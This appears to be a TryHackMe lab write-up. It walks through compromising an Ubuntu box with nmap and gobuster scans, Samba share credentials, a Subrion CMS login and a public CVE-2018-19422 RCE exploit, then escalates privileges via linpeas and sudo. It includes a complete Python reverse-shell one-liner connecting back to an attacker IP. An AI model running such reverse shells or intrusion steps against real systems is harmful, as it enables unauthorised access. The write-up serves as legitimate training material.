# 1. Overview

```
- Platform - Tryhackme
- Difficulty - Easy
- Operating System - Linux
- Skills Learned - Privilege Escalation
```

---

# 2. Reconnaissance

```
- Lets start the lab with nmap scan.
  
nmap -sC -sV -A -O -T4 10.49.147.35
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-31 10:13 IST
Nmap scan report for 10.49.147.35
Host is up (0.017s latency).
Not shown: 996 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 10:8a:f5:72:d7:f9:7e:14:a5:c5:4f:9e:97:8b:3d:58 (RSA)
|   256 7f:10:f5:57:41:3c:71:db:b5:5b:db:75:c9:76:30:5c (ECDSA)
|_  256 6b:4c:23:50:6f:36:00:7c:a6:7c:11:73:c1:a8:60:0c (ED25519)
80/tcp  open  http        Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.18 (Ubuntu)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/31%OT=22%CT=1%CU=44509%PV=Y%DS=3%DC=T%G=Y%TM=6B35DD
OS:8E%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=10B%TI=Z%CI=I%II=I%TS=8)SE
OS:Q(SP=103%GCD=1%ISR=10A%TI=Z%II=I%TS=8)SEQ(SP=107%GCD=1%ISR=10B%TI=Z%CI=I
OS:%II=I%TS=8)SEQ(SP=108%GCD=1%ISR=109%TI=Z%CI=I%II=I%TS=8)SEQ(SP=108%GCD=1
OS:%ISR=10C%TI=Z%CI=I%II=I%TS=8)OPS(O1=M4E8ST11NW7%O2=M4E8ST11NW7%O3=M4E8NN
OS:T11NW7%O4=M4E8ST11NW7%O5=M4E8ST11NW7%O6=M4E8ST11)WIN(W1=68DF%W2=68DF%W3=
OS:68DF%W4=68DF%W5=68DF%W6=68DF)ECN(R=Y%DF=Y%T=40%W=6903%O=M4E8NNSNW7%CC=Y%
OS:Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40
OS:%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q
OS:=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A
OS:=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%R
OS:UCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 3 hops
Service Info: Host: TECHSUPPORT; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-time: 
|   date: 2026-12-31T04:43:54
|_  start_date: N/A
|_clock-skew: mean: -1h50m00s, deviation: 3h10m30s, median: -1s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.3.11-Ubuntu)
|   Computer name: techsupport
|   NetBIOS computer name: TECHSUPPORT\x00
|   Domain name: \x00
|   FQDN: techsupport
|_  System time: 2026-12-31T10:13:53+05:30
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

TRACEROUTE (using port 3306/tcp)
HOP RTT      ADDRESS
1   28.50 ms 192.168.128.1
2   ...
3   29.15 ms 10.49.147.35

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 32.53 seconds
```

```
- The scan revealed so many things so first lets visit port 80.
```

![Pasted image 20261231124256](../../../../Images/Pasted%20image%2020261231124256.png)

```
- Its just a apache2 ubuntu default page so lets brute force its directory also lets enumerate this smb service.
```

## - Gobuster result

```
gobuster dir -u "http://10.49.147.35/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -x js,php,txt,html,git

===============================================================
Gobuster v3.8
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.49.147.35/
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8
[+] Extensions:              php,txt,html,git,js
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index.html           (Status: 200) [Size: 11321]
/wordpress            (Status: 301) [Size: 316] [--> http://10.49.147.35/wordpress/]
/test                 (Status: 301) [Size: 311] [--> http://10.49.147.35/test/]
/phpinfo.php          (Status: 200) [Size: 94936]
/server-status        (Status: 403) [Size: 277]
Progress: 1323348 / 1323348 (100.00%)
===============================================================
Finished
===============================================================
```

```
- It showed bunch of results but first lets visit "/phpinfo.php"
  
- Also during smb enumeration i found something.
```

![Pasted image 20261231125010](../../../../Images/Pasted%20image%2020261231125010.png)

```
- I found this disk known as websvr so i tried to access it which gave me some credentials.
```

![Pasted image 20261231125139](../../../../Images/Pasted%20image%2020261231125139.png)

![Pasted image 20261231125245](../../../../Images/Pasted%20image%2020261231125245.png)

```
- Lets decode it using cyberchef
- Now we have both username and password
  admin:Scam2021
- Also its written as "Subrion creds" so i searched it on google found its crm so first thing i did is try to access it.
```

![Pasted image 20261231125347](../../../../Images/Pasted%20image%2020261231125347.png)

```
- I searhed this but it gave me a timeout and this url "http://10.0.2.15/subrion/subrion/"
  
- So i tried directory brute force into it and found
  "http://10.49.147.35/subrion/panel/"
  
- I logged in with the creds i found earlier.
  admin:Scam2021
```

![Pasted image 20261231125847](../../../../Images/Pasted%20image%2020261231125847.png)

---
# 3. Initial Access

![Pasted image 20261231130912](../../../../Images/Pasted%20image%2020261231130912.png)

```
- After logging in i found this interface
```

![Pasted image 20261231131047](../../../../Images/Pasted%20image%2020261231131047.png)

```
- So in this interface we can see on the bottom left corner the version of this subrion cms so i searched it on google for any cve and found one.
```

![Pasted image 20261231132532](../../../../Images/Pasted%20image%2020261231132532.png)

```
- I found this github. I followed the given steps and got the initial access -
  "https://github.com/hev0x/CVE-2018-19422-SubrionCMS-RCE"
```

![Pasted image 20261231132658](../../../../Images/Pasted%20image%2020261231132658.png)

```
- Next thing i did is to get python reverse shell
  
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.147.145",9001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'

```

![Pasted image 20261231134124](../../../../Images/Pasted%20image%2020261231134124.png)

---
# 4. Privilege Escalation

```
- I did so much manual recon but it was not worth it so i decided to run linpeas.sh also in home directory there is a scamsite user so linpeas helped me to find this user password.
```

![Pasted image 20261231144953](../../../../Images/Pasted%20image%2020261231144953.png)

```
- After logging in into this user i ran "sudo -l" 
```

![Pasted image 20261231145342](../../../../Images/Pasted%20image%2020261231145342.png)

```
- So i searched this on gtfobins and found this we can read file using this command so i used it to read root file and got the flag.
```

![Pasted image 20261231150208](../../../../Images/Pasted%20image%2020261231150208.png)

![Pasted image 20261231150416](../../../../Images/Pasted%20image%2020261231150416.png)

---
